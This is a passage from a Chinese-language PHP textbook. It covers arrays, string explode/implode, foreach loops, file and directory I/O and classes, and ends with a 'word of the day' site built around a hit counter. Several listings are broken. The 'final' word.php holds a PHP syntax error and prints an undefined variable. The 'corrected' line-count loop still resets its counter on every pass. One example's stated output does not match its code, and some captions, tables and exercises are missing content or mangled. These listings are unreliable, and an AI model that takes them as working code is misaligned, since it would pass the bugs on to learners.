如示例 5.57 所示，使用 `array_push`、`array_pop`、`array_shift` 和 `array_unshift` 函数相对容易地在数组的开头和结尾添加和删除元素。删除特定索引处的元素则不太直观。你可以使用 `array_splice` 函数，它接受你的数组、起始索引、长度以及要放置的项目列表。如果不提供任何替换项目列表，则该范围将被替换为空。示例 5.58 演示了这种惯用法。

| 函数 | 描述 |
| :--- | :--- |
| array_diff(a1, a2, ...) | 仅包含在 a1 中找到的元素的数组 |
| array_fill(start, length, val) | 创建包含特定值多个副本的数组 |
| array_filter(a, f) | 根据给定函数过滤元素 |
| array_flip(a) | 新数组，其中键和值互换 |
| array_intersect(a1, a2, ...) | 包含在所有其他数组中找到的元素的数组 |
| array_key_exists(key, a) | 如果给定键索引在数组中找到，则返回 TRUE |
| array_map(f, a) | 将给定函数应用于所有元素 |
| array_merge(a1, a2, ...) | 包含在其他数组中找到的元素并集的数组 |
| array_product(a) | 乘以所有元素并返回乘积 |
| array_push(a, val), array_pop(a) | 从数组尾部添加/删除元素（用于将数组作为堆栈） |
| array_unshift(a, val), array_shift(a) | 从数组前部添加/删除元素（用于将数组作为列表或队列） |
| array_rand(a), array_rand(a, count) | 返回一个或多个随机选择的索引 |
| array_reduce(a, f, init) | 使用连接函数合并数组的值 |
| array_reverse(a) | 反转数组中元素的顺序并返回结果 |
| array_search(val, a) | 返回 val 首次找到的索引，或返回 FALSE |
| array_slice(a, start, len) | 仅返回给定索引的子数组 |
| array_splice(a, i, len, a2) | 用 a2 替换 a 中索引 i 处的 len 个元素 |
| array_sum(a) | 添加所有元素并返回总和 |
| array_unique(a) | 返回没有重复值的新数组 |
| count(a) | 返回数组中的元素数量 |
| explode(delim, s), implode(delim, a) | 将字符串拆分为数组并将其重新组合 |
| in_array(val, a) | 如果找到给定值，则返回 TRUE |
| list($var1, $var2, ...) | 将数组内容解包到变量中 |
| range(start, end) range(start, end, step) | 创建从 start 到 end 的数字数组，步长为 step |
| rsort(a) | 将数组原地降序排序 |
| shuffle(a) | 将元素重新排列为随机顺序，原地进行 |
| sort(a) | 将数组原地升序排序 |
| usort(a, f) | 根据给定函数对数组元素进行排序 |

该示例还展示了 unset 方法的用法，该方法会强制从数组中删除单个索引。然而，与 array_splice 不同，这不会将其他元素移动以覆盖被删除元素的索引。相反，它实际上在数组中留下了一个空洞，在空出的索引处没有元素。请注意在输出中，第二个 print_r 输出文本在索引 [0] 和 [2] 处有元素，但在 [1] 处没有；这很奇怪。这通常不是你想要的，因此我们建议使用 array_splice。

```
<pre>
<?php
$grades = array(50, 60, 70, 80, 90, 100);

# removal 1: splice (replaces a range with nothing) (recommended)
array_splice($grades, 2, 3);
print "grades array contains " . count($grades) . " elements.\n";
print_r($grades);

# removal 2: unsetting an element (makes a hole in the array)
unset($grades[1]);
print "grades array contains " . count($grades) . " elements.\n";
print_r($grades);
?>
</pre>
```

grades array contains 3 elements.
Array
(
    [0] => 50
    [1] => 60
    [2] => 100
)

grades array contains 2 elements.
Array
(
    [0] => 50
    [2] => 100
)

### 示例 5.58 从数组中删除元素

字符串可以拆分或标记为数组，例如将“hello how are you”转换为数组（“hello”, “how”, “are”, “you”）以及反之。内置的 explode 和 implode 函数分别将字符串拆分为数组，并将数组合并为统一字符串。示例 5.59 显示语法，示例 5.60 演示了两个函数的用法。

```
$array = explode(delimiter, string);
$string = implode(delimiter, array);
```

### 示例 5.59 字符串拆分/合并的语法模板

```
$s = "UM CSE 190 M";
$a = explode(" ", $s);    # ("UM", "CSE", "190", "M")
$s2 = implode("...", $a); # "UM...CSE...190...M"
```

### 示例 5.60 字符串拆分/合并

PHP 是为复杂文本处理而构建的。对于更复杂的字符串拆分和搜索，稍后我们将使用一种称为正则表达式的功能。

还有另一个我们想简要提及的有用数组函数，称为 list。list 函数接受一组变量名作为参数，通常用于赋值（=）语句的左侧，右侧是一个数组。list 调用用于将右侧数组的内容解包到左侧的变量中。示例 5.61 中的代码演示了 list 函数。当你处理数组但希望为其每个元素命名以便在程序后面引用时，这很有用。我们将在本章的案例研究中使用此函数。

```php
$stooges = array("larry", "moe", "curly");
list($l, $m, $c) = $stooges; # $l = "larry", $m = "moe", $c = "curly"
```

### 示例 5.61 使用 list 函数解包数组

## 5.4.4 foreach 循环

可以使用 for 循环和索引变量来访问数组的内容，以引用每个元素。例如，示例 5.62 中的 array_max 函数接受一个数组作为参数并返回数组中最大的整数值。

```php
function array_max($a) {
    $largest = $a[0];
    for ($i = 0; $i < count($a); $i++) {
        $largest = max($largest, $a[$i]);
    }
    return $largest;
}
```

### 示例 5.62 使用 for 循环遍历数组

由于像上面这样的数组遍历循环非常常见，PHP 有一种专门用于遍历数组的特殊循环。foreach 循环是遍历数组中每个元素的便捷方式，它将每个元素存储到临时变量中，而不是通过索引访问。示例 5.63 显示了一般语法。示例 5.64 包含使用 foreach 循环重写的 array_max 函数。

```php
foreach ($array as $element) {
    statements;
}
```

### 示例 5.63 foreach 循环的语法模板

```php
function array_max($a) {
    $largest = $a[0];
    foreach ($a as $num) {
        $largest = max($largest, $num);
    }
    return $largest;
}
```

### 示例 5.64 使用 foreach 循环遍历数组

foreach 很有用，而且比经典的 for 循环更悦目，但它确实有局限性。例如，不能使用 foreach 循环来修改元素，因为迭代期间使用的变量只是它所代表的实际数组元素的副本。在上面的代码中，如果我们尝试调整 $num 的值，它将更改 $num 的值，但不会更改数组中对应实际元素的值。

在数组具有非连续索引的情况下，foreach 循环也比 for 循环更易于使用，例如示例 5.55 中的 $autobots 数组。





## 5.4.5 文件 I/O

如本章开头所述，服务器端 Web 编程最有用的原因之一是它允许你访问服务器上的资源。服务器上最有用的资源之一就是其文件。在本节中，我们将讨论如何打开、读取和写入文件。PHP 有许多用于访问服务器文件系统的函数，如表 5.23 所示。

| Function | Description |
| :--- | :--- |
| chmod(f, mode), chgrp(f, group), chown(f, owner) | 更改文件的权限、组或所有者 |
| copy(src, dst) | 将文件复制到另一个位置 |
| disk_free_space(dir) | 指定文件系统上可用的字节数 |
| file(f) file(f, flags) | 将给定文件的行作为字符串数组返回（使用 FILE_IGNORE_NEW_LINES 删除 \n） |
| file_exists(f) | 如果找到给定文件，则返回 TRUE |
| file_get_contents(f) | 将给定文件的文本作为字符串返回 |
| file_put_contents(f, text) file_put_contents(f, text, flags) | 将文本写入文件，替换先前的内容（使用 FILE_APPEND 标志以追加代替） |
| glob(pattern) | 返回与模式匹配的文件名数组 |
| filemtime(f) | 文件最后修改时间的整数时间戳 |
| fileperms(f) | 文件权限的八进制整数 |
| filesize(f) | 将给定文件的大小作为 int 返回 |
| is_dir(f) | 如果找到文件且是目录，则返回 TRUE |
| is_readable(f), is_writable(f) | 如果文件可读/可写，则返回 TRUE |
| mkdir(dir) mkdir(dir, perms, recursive) | 创建新目录 |
| rename(src, dst) | 将文件重命名为新名称 |
| rmdir(dir) | 删除目录（必须为空） |
| scandir(dir) | 返回目录中所有文件名的数组 |
| unlink(f) | 删除文件 |

表 5.23 文件 I/O 函数

你可以从 file_get_contents 中获得很大帮助，它接受文件路径字符串作为参数，并将文件内容作为字符串返回。（如果文件不存在，则返回空字符串并发出警告。）要读取并输出 example.txt 的内容，你可以这样写：

```
print file_get_contents("example.txt");
```

（如果你在网页中打印文件内容，除非将其包含在 pre 块中或以其他方式保留空白，否则浏览器会破坏文件中的空白和换行。）

当文件丢失、无法读取或出现其他问题时，文件命令会发出警告。默认情况下，这些警告会在页面的 HTML 输出中显示为加粗的错误消息。如果你不希望给定命令在执行时显示任何错误或警告，可以在该命令前加上 @ 符号，这将抑制这些消息。例如：

```php
$text = @file_get_contents("example.txt"); # will not print any warnings
print $text;
```

你可以使用 file_put_contents 向文件写入内容，它接受文件名和字符串作为参数，并将字符串写入文件，覆盖任何先前的内容。（如果文件之前不存在，则会创建它。）示例 5.65 中的函数反转了文件中行的顺序。

```php
# Reverses the order of the lines in the file with the given name.
function reverse_lines($filename) {
    $text = file_get_contents($filename);
    $lines = explode("\n", $text);
    $lines = array_reverse($lines);
    $text = implode("\n", $lines);
    file_put_contents($filename, $text);
}
```

### 示例 5.65 读取和写入文件

示例 5.65 中的 reverse_lines 函数说明了一种有用的模式：读取文件，使用 explode 将其拆分为行数组，然后操作这些行。如果你愿意，还有另一个名为 file 的函数，它接受文件名并返回表示该文件行的字符串数组。示例 5.66 中展示了 reverse_lines 函数的更简洁版本。

```php
function reverse_lines($filename) {
    $lines = file($filename);
    $lines = array_reverse($lines);
    file_put_contents($filename, implode("", $lines));
}
```

### 示例 5.66 读取和写入文件（精简版）

关于 file 需要记住的一个小麻烦是，它返回的行仍然带有结尾的 \n 换行符。你可能需要根据正在编写的程序类型将它们去除。你可以调用 file(filename, FILE_IGNORE_NEW_LINES) 来去除它们。

一个具体示例有助于说明 file_get_contents 和 file 函数之间的区别。假设文件 example.txt 已放置在与我们的 PHP 程序相同的目录中。表 5.24 总结了对文件调用每个函数时返回的值。file_get_contents 调用将整个文件内容作为一个大字符串返回，而 file 返回一个包含 5 个元素的数组，每个元素对应文件的一行。

| 文件内容 | file_get_contents | file |
|---|---|---|
| Hello how are you? | "Hello\n how are\nyou?\n\n I'm fine\n" | array( "Hello\n", "how are\n", "you?\n", "\n", "I'm fine\n" ) |

表 5.24 文件函数比较

示例 5.67 中的代码计算文件中的空行数量。请注意，我们可以直接在 foreach 循环标题中使用 file 函数的结果，因为 file 返回一个数组。

```php
# Returns how many lines in this file are empty or just spaces.
function count_blank_lines($filename) {
    $count = 0;
    foreach (file($filename) as $line) {
        if (strlen(trim($line)) == 0) {
            $count++;
        }
    }
    return $count;
}
```

### 示例 5.67 计算空行

## 检查目录

先前所示的示例处理的是名称已知的特定文件，但有时你想要处理目录中的所有文件，或搜索名称近似的文件。在这种情况下，你会想要使用 PHP 的目录读取函数。其中最通用的是 scandir，它接受目录名作为参数，并返回目录中所有文件名的数组。示例 5.68 演示了如何使用 scandir。

```php
$folder = "images";
$files = scandir($folder);
foreach ($files as $file) {
    print "I found an image: $folder/$file\n";
}
```

### 示例 5.68 scandir 函数

例如，如果文件夹 images 包含名为 huey.jpg、dewey.jpg 和 louie.jpg 的三张图片，上述函数将产生以下输出：

I found an image: images/.
I found an image: images/..
I found an image: images/dewey.jpg
I found an image: images/huey.jpg
I found an image: images/louie.jpg

令人烦恼的是，当前目录（表示为 "."）及其父目录（表示为 ".."）始终包含在 scandir 返回的结果数组中。你几乎从不想实际处理这些结果，因此需要在代码中跳过它们。示例 5.69 显示了先前示例代码的新版本，其中包含此修复。

```php
$folder = "images";
$files = scandir($folder);
foreach ($files as $file) {
    if ($file != "." && $file != "..") {
        print "I found an image: $folder/$file\n";
    }
}
```

### 示例 5.69 scandir 函数（过滤版）

如果你想要处理目录中特定子集的文件，可以使用另一个名为 `glob` 的函数，而不是 `scandir`。`glob` 是指定一组文件的字符串。glob 可以包含 * 通配符来匹配一组文件。例如，`*.mp3` 匹配所有带有 `.mp3` 扩展名的文件，而 `journal*.d*` 匹配所有名称以单词 "journal" 开头且扩展名以 "d" 开头的文件，例如 `journal2009.doc` 和 `journalism.dat`。

本章前面我们编写了一个名为 `reverse_lines()` 的函数，用于反转文件中行的顺序。示例 5.70 中的代码将反转当前目录中所有 `.txt` 文件的行顺序。

```php
foreach (glob("*.txt") as $filename) {
    reverse_lines($filename);
}
```

### 示例 5.70 glob 函数

scandir 的常见用途是获取特定目录中的文件列表。例如，调用 scandir("data") 返回当前目录中 data/ 子目录的所有文件数组。但是，示例 5.71 中的代码无法正确计算此目录中文件的行数。你能发现错误吗？该代码会产生一堆警告，并输出总行数为 0。这个 bug 很隐蔽；一个错误的参数被传递给了 file 函数。

### 常见错误

打开文件时省略目录名

```php
foreach (scandir("data") as $filename) {
    $count = 0;    # count total lines in all
    if ($filename != "." && $filename != "..") { # files in data/ directory
        $count += count(file($filename));    # (does not work)
    }
}
print "$count total lines in all files.\n";
```

### 示例 5.71 常见错误：省略目录名

假设 data 目录中包含名为 example1.txt 和 example2.txt 的文件。调用 scandir("data") 返回包含四个元素的数组：(".", "..", "example1.txt", "example2.txt")。但是，当我们尝试使用 file 打开每个元素并计算其行数时，我们只指定了文件名，而没有指定目录。当前目录中没有名为 example1.txt 的文件，调用 file("example1.txt") 将失败。

我们应该改为调用 file("data/example1.txt") 来打开此文件。换句话说，在打开该目录中的任何文件时，都必须将正在扫描的目录名作为前缀附加。示例 5.72 显示了修正后的代码。请注意我们如何在文件名前加上 data/。

```php
foreach (scandir("data") as $filename) {
    $count = 0;    # count total lines in all
    if ($filename != "." && $filename != "..") { # files in data/ directory
        $count += count(file("data/$filename")); # (fixed)
    }
}
print "$count total lines in all files.\n";
```

### 示例 5.72 修正目录名错误

glob 函数没有这个问题。如果你改为调用 glob("data/*")，你会在返回的数组中得到完整的相对路径字符串，例如 "data/example1.txt"。





## 5.4.6 类与对象

虽然许多 PHP 程序可以使用变量和函数等简单代码编写，但许多较大的程序从面向对象编程中受益，将任务分解为一组交互的类和对象。在本节中，我们将简要展示在 PHP 中构建和使用类的基础知识。我们假设读者已从 Java、C++、Python 或其他语言等其他地方熟悉类和对象的概念。

面向对象编程的一个关键方面是理解类内部代码与使用该类的外部代码之间的区别。使用类的代码称为客户端代码。PHP 类通常定义在其自己的文件中，单独的客户端代码文件包含该类并使用它。

示例 5.73 显示了声明类的语法。与许多语言一样，PHP 类将成员声明为 public 或 private，将私有成员的范围限制为仅对类本身可见。存储在每个对象中的数据由称为字段的变量表示，这些字段通常声明为私有。对象行为作为方法实现，方法的声明语法与函数相同（加上可选的访问修饰符，通常设置为 public）。

客户端使用 new 关键字构造对象，如示例 5.76 所示。创建新对象时执行的代码称为构造函数。如果你想控制新对象的初始化方式（例如对象字段的初始值，或创建时传递的参数），可以通过在类中编写名为 __construct() 的函数来实现构造函数。这种不幸而奇怪的语法反映了 PHP 最初并未考虑面向对象编程，这些功能不得不在事后添加到语言中，导致一些不寻常的命名和语法。（还有其他特殊的“下划线”函数，例如 __toString() 用于使对象可打印。）

```php
class name {
    private $name;             # field (data in each object)
    public function __construct(name) { # constructor (initializes new objects)
        statements;
    }
    public function name(parameters) {  # method (behavior of each object)
        statements;
    }
}
```

### 示例 5.73 PHP 类语法模板

类中一个重要的概念是，类中编写的代码作为创建该类型的每个对象的模板。每个对象都会收到其自身的字段和方法副本，这些字段和方法可以在其上调用。类中的方法和构造函数知道它们被调用的对象；据说它们在该对象的上下文中执行。它们可以使用名为 $this 的引用变量引用该对象。“this”概念通常称为隐式参数。你的代码可以使用对象解引用“箭头”运算符 -> 访问当前对象的字段和方法。示例 5.74 显示了语法。

```php
$this->fieldName
$this->methodName(parameters);
```

### 示例 5.74 this 关键字（隐式参数）

示例 5.75 中显示了一个完整的类。该类实现了用于存款和取款的银行账户。账户余额不能为负，因为 deposit 和 withdraw() 会测试其参数的值。该类展示了将字段设为私有的有用性，以便客户端无法直接修改余额。该类提供 getBalance 和 getName 方法，以便客户端可以读取（但不能修改）每个账户字段的值。此类方法称为访问器。

```php
<?php
# A BankAccount represents a user's financial information (balance >= 0.00).
class BankAccount {
    private $name;
    private $balance;

    # Creates a new account with the given name and no money ($0.00).
    public function __construct($name) {
        $this->name = $name;
        $this->balance = 0.00;
    }

    # Returns the amount of money remaining in this account.
    public function getBalance() {
        return $this->balance;
    }

    # Returns the name of the user of this account.
    public function getName() {
        return $this->name;
    }

    # Adds the given amount to this account's balance (if non-negative).
    public function deposit($amount) {
        if ($amount >= 0.00) {
            $this->balance += $amount;
        }
    }

    # Removes the given amount from the user's balance (if non-negative).
    public function withdraw($amount) {
        if ($amount >= 0.00 && $amount <= $this->balance) {
            $this->balance -= $amount;
        }
    }

    # Returns a String representation such as "Joe Smith: $2.55".
    public function __toString() {
        return "" . $this->name . ", $" . $this->balance . "]";
    }
}
?>
```

### 示例 5.75 BankAccount 类（BankAccount.php）

示例 5.76 中显示了一个示例客户端文件。客户端包含 BankAccount.php 文件，然后用它来构建两个账户对象并与之交互。请注意，非法操作（例如尝试取出过多金额或存入负数金额）会被账户对象方法中的 if 语句代码阻止，从而防止余额为负。

```php
<?php
// client code that uses BankAccount class
include("BankAccount.php");
$account1 = new BankAccount("Ica");
$account1->deposit(5.00);
$account1->withdraw(1.25);
$account1->withdraw(1000.00); # this will be blocked

$account2 = new BankAccount("Tim");
$account2->deposit(999.00);
$account2->deposit(-15.00); # this will be blocked
?>

<div>
<!-- displaying the objects will call their __toString methods -->
<strong>Account 1:</strong> <?= $account1 ?> <br />
<strong>Account 2:</strong> <?= $account2 ?>
</div>
```

账户 1: (Ica, $3.75)
账户 2: (Tim, $999)

### 示例 5.76 使用 BankAccount 类的客户端程序（use_account.php）

对使用对象的客户端代码有用的一个函数是 var_dump，它会打印对象状态的详细显示。它类似于用于数组的 print_r，但细节更多。var_dump 函数可以传递任何值（或多个值），例如整数或数组，但它在对象上最有用，因为它会以极大的细节显示对象的完整状态。示例 5.77 显示了使用前一示例中的一个账户对象调用此函数的示例，以及生成的输出。

```
var_dump($account1);
object(BankAccount)(1) {
  private 'name' => string 'Ica' (length=3)
  private 'balance' => float 3.75
}
```

### 示例 5.77 使用 var_dump 显示对象状态

PHP 还有许多其他面向对象功能，例如静态成员、继承、接口和抽象类，但详细讨论这些功能超出了本教材的范围。本节仅旨在作为介绍。有关更多信息，请参阅本章参考部分列出的 PHP 对象教程，或自行在线搜索。

## 自我检查

14. 以下代码的输出是什么？

```php
function mystery($c, $a, $b) {
    print $b . " + " . $c . " = " . $a . "\n";
}

$a = 4;
$b = 7;
$c = -2;
mystery($a, $b, $c);
mystery($c, 3, $a);
mystery($a + $b, $b + $c, $c + $a);
```

15. 编写一个名为 quadratic 的函数，它接受三个整数系数 a、b 和 c 作为参数，并将它们视为形式为 ax^2 + bx + c = 0 的二次方程的系数。使用二次公式求解该方程并返回其一个根。二次公式指出，二次方程的两个根可以按以下方式计算：-b ± √(b² - 4ac) / 2a

16. 以下代码结束时数组 $a 的内容是什么？

```php
$a = array(1, 2, 3);
```

17. 函数 mystery 运行后，以下各数组的内容是什么？

```php
function mystery($list) {
    for ($i = 0; $i < count($list) - 1; $i++) {
        if ($list[$i] > $list[$i + 1]) {
            $list[$i + 1]++;
        }
    }
}
```

- $a = array(14, 7);
- mystery($a);
- $b = array(7, 1, 3, 2, 0, 4);
- mystery($b);
- $c = array(10, 8, 9, 5, 5);
- mystery($c);
- $d = array(12, 11, 10, 10, 8, 7);
- mystery($d);

18. 编写一段 PHP 代码，从当前目录读取所有带 .png 扩展名的图像文件，并在 img 标签中显示每个文件。




## 5.5 案例研究：每日一词

在本节中，我们将编写一个更大的示例，将本章迄今所学的许多PHP概念、语法规则、语句和函数结合起来。假设我们被要求创建一个网页，通过显示一个单词、其词性（如名词或动词）及其定义，来帮助某人扩大词汇量，展示“每日一词”。输入的单词和定义集将来自我们Web服务器上的一个文本文件。你可以通过在网上搜索“words.txt”在许多地方找到包含单词和定义的文件；本章的参考资料部分有一个指向此类文件的直接链接。

该网站将分为两个页面：一个是解释网站的主索引页面，另一个是显示用户随机每日一词的第二个页面。（网站内容可能全部放在一个页面上，但我们想练习编写多页面网站。）索引页面底部应包含一个“命中计数器”，告诉我们页面被访问了多少次。每次用户获取索引页面时，命中计数器都应递增。此计数器应存储在Web服务器上的一个文本文件中。页面的所需外观分别如图5.4和图5.5所示。

### GRE词汇每日一词

欢迎来到Jessica的GRE词汇每日一词页面！每次您访问时，都会显示一个随机单词及其定义

- 查看我的每日一词！

此页面已被访问163次。

图5.4 每日一词，索引页面

![](img/b9238616310716971170a44e5b96fc70_211_0.png)

### GRE词汇每日一词

![](img/b9238616310716971170a44e5b96fc70_211_1.png)

您的每日一词是：

pyrrhic - 形容词。

代价高昂到抵消或超过其预期效益的程度

图5.5 每日一词，单词定义页面

以下是逐步解决此问题的大致步骤：

- 1. 编写不带命中计数器的索引页面。该页面不包含PHP代码，因此编写起来会更简单。
- 2. 使用CSS为索引页面应用基本样式。
- 3. 将命中计数器添加到索引页面。
- 4. 编写每日一词页面的基本HTML骨架。
- 5. 向该页面添加任何交互式PHP内容，例如查找随机单词并显示它。

### 5.5.1 索引页面

首先让我们处理索引页面。它将存储为index.php；这个文件名很有用，因为它对Web服务器有特殊含义。如果你不指定文件名，名为index.html或index.php的文件将被用作Web服务器上的默认文件名。例如，如果我稍后将我的index.php页面上传到http://www.example.com/的Web服务器，你可以通过输入http://www.example.com/index.php或较短的http://www.example.com/（不带文件名）来查看该页面。

### 初始HTML内容

让我们先编写这个页面的初始存根版本，暂时忽略命中计数器。其代码如示例5.78所示。回到图5.4，该页面由一个一级标题、一段说明文字、一个指向每日一词页面的链接以及一段显示命中计数器值的段落组成。我们还将链接到一个名为word.css的样式表，其中包含两个页面的CSS样式。目前，我们只需在命中计数器应放置的位置放置一个???。

目前，我们只需在命中计数器应放置的位置放置一个???。

```html
<!DOCTYPE html>
<html>
<head>
<title>Word of the Day</title>
<link href="word.css" type="text/css" rel="stylesheet" />
</head>
<body>
<h1>GRE Vocab Word of the Day</h1>
<p>
Welcome to Jessica's GRE vocab word of the day page! Each time you visit, a random word and its definition will be shown.
</p>
<p><a href="word.php">See my word of the day!</a></p>
<hr />
<p>This page has been accessed ??? times.</p>
</body>
</html>
```

示例5.78 index.php的初始版本

### 索引页面的基本样式

CSS规则相当简单；只是一些字体/颜色设置，以使页面看起来整洁。示例5.79显示了完整的CSS文件。

```css
blockquote {
 font-style: italic;
}
body {
 background-color: white;
 padding: 1em 2em;
 font-family: Garamond, serif;
 font-size: 14pt;
}
```

示例5.79 word.css的初始版本

### 命中计数器

现在让我们来看看命中计数器。这是活动的Web内容，而不仅仅是静态页面的一部分；它在每次页面加载时都会改变。因此，我们需要在这里编写一些PHP代码。基本思路是，我们将创建一个名为`hits.txt`的文本文件，其内容是一个表示到目前为止页面命中次数的整数。每次页面加载时，我们将从文件中读取该整数，将其递增，在页面上显示它，并将递增后的值写回文件。代码如下所示：

```php
$hits = file_get_contents("hits.txt");
$hits++;
file_put_contents("hits.txt", $hits);
```

但是前面的代码风格不太好。我们应该将其放入一个函数中以便于结构化，并且应该将文件名设为常量，以便在必要时可以在一个位置更轻松地更改。我们的函数将读取命中次数，将其递增，将递增后的值写回文件，并返回命中计数。此外，前面的代码没有考虑到文件可能不存在的情况，例如页面第一次加载时。我们可以使用`file_exists`函数来检查这种情况。示例5.80中的代码实现了我们的命中计数器函数。代码将放在index.php的顶部。

```php
<?php
$HIT_COUNTER_FILENAME = "hits.txt";

// Reads hit count from disk, increments/writes it, and returns it.
function hit_counter() {
 global $HIT_COUNTER_FILENAME;
 if (file_exists($HIT_COUNTER_FILENAME)) {
 $hits = file_get_contents($HIT_COUNTER_FILENAME);
 } else {
 $hits = 0;
 }
 $hits++;
 file_put_contents($HIT_COUNTER_FILENAME, $hits);
 return $hits;
}
?>
```

示例5.80 命中计数器函数

现在我们有了`hit_counter`函数，需要在页面主体中调用它以在页面上显示命中计数器。我们将为此使用PHP表达式块。示例5.78中带有???的最后一段应替换为：

```php
<p>This page has been accessed <?= hit_counter() ?> times.</p>
```

### 5.5.2 单词定义页面

现在让我们将注意力转向读取和显示每日一词的页面。单词存储在文件words.txt中，每行包含一个单词、其词性及其定义，由制表符分隔。示例5.81显示了文件可能内容的一部分。

```
prothalamion noun a song in celebration of a marriage
atrabilious adjective given to or marked by melancholy; GLOOMY
pyrrhic adjective costly to the point of negating benefits
```

示例5.81 输入文件words.txt的摘录

### 定义页面的初始HTML内容

示例5.82展示了word.php的初步HTML尝试。回到图5.5，该页面应包含一个描述性的一级标题、两行每行六个图像（图像将来自与我们网页同一目录下名为vocab.jpg的文件），以及关于每日一词的几段文字。目前，我们将忽略最棘手的部分（读取和显示每日一词），并用???代替。

```html
<!DOCTYPE html>
<html>
<head>
<title>Word of the Day</title>
<link href="word.css" type="text/css" rel="stylesheet" />
</head>
<body>
<h1>GRE Vocab Word of the Day</h1>
<div>
<img src="vocab.jpg" alt="vocab guy" />
<img src="vocab.jpg" alt="vocab guy" />
<img src="vocab.jpg" alt="vocab guy" />
<img src="vocab.jpg" alt="vocab guy" />
<img src="vocab.jpg" alt="vocab guy" />
<img src="vocab.jpg" alt="vocab guy" /> <br />
<img src="vocab.jpg" alt="vocab guy" />
<img src="vocab.jpg" alt="vocab guy" />
<img src="vocab.jpg" alt="vocab guy" />
<img src="vocab.jpg" alt="vocab guy" />
<img src="vocab.jpg" alt="vocab guy" />
<img src="vocab.jpg" alt="vocab guy" /> <br />
</div>
<p>Your word of the day is:</p>
???
</body>
</html>
```

示例5.82 word.php的初始版本

### 使用PHP改进页面内容

代码在几个方面都不够理想。首先，它连续有十二个冗余的img标签；我们可以更好地使用for循环来表示这种重复：


```php
for ($row = 1; $row <= 2; $row++) {
    for ($col = 1; $col <= 6; $col++) {
?>
    <img src="vocab.jpg" alt="vocab guy" />
<?php
    }
?>
<br />
<?php
}
?>
```

另外，页面的前十行（head 部分、body 的开始部分以及一级标题）与 index.php 中的完全相同。当我们有像这样包含大量相同 HTML 文本的页面时，消除冗余的优雅方法是将重复代码放入单独的文件中，并使用 include 函数将该文件包含到两个页面中，如前面本章所述。这个共享文件（我们将其命名为 top.html）的内容如示例 5.83 所示。

### 示例 5.83 共享文件 top.html

可以从 index.php 和 word.php 中删除重复内容，并替换为：
include("top.html");

## 显示每日单词

现在让我们来处理棘手的部分：读取并显示每日单词。让我们为此创建另一个名为 read_random_word 的新函数。该函数必须从文件中获取一个随机单词，并在页面上显示其定义。它将执行以下步骤：

- 使用 file 函数读取文件的行。每行包含一个单词及其定义。
- 使用 rand 函数随机选择其中一行。
- 使用 explode 拆分行的制表符分隔标记（单词、词性、定义）。
- 使用 list 函数将这些标记存储到变量中。
- 返回 HTML 模式，并在 blockquote 标签中将标记作为输出显示。

示例 5.84 显示了实现每个步骤的函数代码。

```php
<?php
include("top.html");
$WORDS_FILENAME = "words.txt";

# reads a random word line from disk and displays its text
function read_random_word() {
global $WORDS_FILENAME;
$lines = file($WORDS_FILENAME);
$random_index = rand(0, count($lines) - 1);
$random_line = $lines[$random_index];
$tokens = explode("\t", $random_line);
list($word, $part, $definition) = $tokens;
?>

<blockquote>
<p>
<?= $word ?> -
<span class="partofspeech"><?= $part ?></span>. <br />
<?= $definition ?>
</p>
</blockquote>

<?php
}
?>
```

### 示例 5.84 读取随机词汇单词的函数

word.php 中带有 ??? 的部分现在可以替换为对我们新函数的调用。

```php
<p>Your word of the day is:</p>
<?php
read_random_word();
?>
```

我们基本完成了；现在让我们向 CSS 文件添加另一个样式，以使单词的词性显示为等宽字体的 span。

```css
.partofspeech {
 font-family: monospace;
 font-weight: bold;
}
```

## 5.5.3 最终文件内容

在讨论过的所有更改之后，我们得到了示例 5.85 到示例 5.88 中所示的最终四个页面文件。这些文件，加上 vocab.jpg 图像和 words.txt 输入文件，构成了整个完成的两页网站。

```php
<?php
include("top.html");
$HIT_COUNTER_FILENAME = "hits.txt";

# Reads hit count from disk, increments/writes it, and returns it.
function hit_counter() {
    global $HIT_COUNTER_FILENAME;
    if (file_exists($HIT_COUNTER_FILENAME)) {
        $hits = file_get_contents($HIT_COUNTER_FILENAME);
    } else {
        $hits = 0;
    }
    $hits++;
    file_put_contents($HIT_COUNTER_FILENAME, $hits);
    return $hits;
}
?>
<p>Welcome to Jessica's GRE vocab word of the day page! Each time
you visit, a random word and its definition will be shown.</p>
<p><a href="word.php">See my word of the day!</a></p>
<p>This page has been accessed <?= hit_counter() ?> times.</p>
</body>
</html>
```

### 示例 5.85 index.php 的最终内容

```html
<!DOCTYPE html>
<html>
<head>
<title>Word of the Day</title>
<link href="word.css" type="text/css" rel="stylesheet" />
</head>
<body>
<h1>GRE Vocab Word of the Day</h1>
```

### 示例 5.86 top.html 的最终内容

```css
blockquote {
    font-style: italic;
}
body {
    padding: 1em 1em;
    font-family: Garamond, serif;
    font-size: 14pt;
}
.partofspeech {
    font-family: monospace;
    font-weight: bold;
}
```

### 示例 5.87 word.css 的最终内容

```php
<?php
include("top.html");
$WORDS_FILENAME = "words.txt";

# reads a random word line from disk and displays its text
function read_random_word() {
    global $WORDS_FILENAME;
    $lines = file($WORDS_FILENAME);
    $random_index = rand(0, count($lines) - 1);
    $random_line = $lines[$random_index];
    $tokens = explode("\t", $random_line);
    list($word, $part_of_speech, $definition) = $tokens;
    ?><blockquote>
<p><?= $word ?> -
<span class="partofspeech"><?= $part ?></span>. <br />
<?= $definition ?>
</p>
</blockquote>
<?php
}
?>
<div>
<?php
for ($row = 1; $row <= 2; $row++) {
    for ($col = 1; $col <= 6; $col++) {
        ?><img src="vocab.jpg" alt="vocab guy" />
        <?php
    }
    <br />
    <?php
}
?>
</div>
<p>Your word of the day is:</p>
<?php
read_random_word();
?>
</body>
</html>
```

### 示例 5.88 word.php 的最终内容

## 章节总结

- PHP 是一种免费、动态、弱类型的过程式编程语言，用于编写在 Web 服务器上执行的程序。
- 当客户端从服务器请求 PHP 文件时，服务器读取程序文件并执行它。程序的输出随后通过网络发送回客户端。
- PHP 包含 int、float、boolean、string、array、object 和 NULL 类型。PHP 会根据需要在类型之间进行转换，并且在混合类型时通常会做“正确的事”。
- 变量的值可以直接注入字符串；这称为解释字符串。
- PHP 可以将任何值用作布尔测试；等于 0、空字符串、NULL 或空数组的值被视为“假值”，所有其他值都被视为“真值”。
- PHP 支持标准控制语句，如 if/else、for 和 while，以及一种特殊的 foreach 循环，用于遍历数组的内容。
- PHP 代码可以嵌入到 HTML 页面中。这提供了更无缝、更易读的源代码，并帮助您避免输出 HTML 文本的混乱 print 语句。
- 表达式块对于将单个表达式的结果嵌入页面很有用。
- PHP 允许您通过将代码放入函数中，并使用 include 函数将整个文件相互包含，来减少冗余。
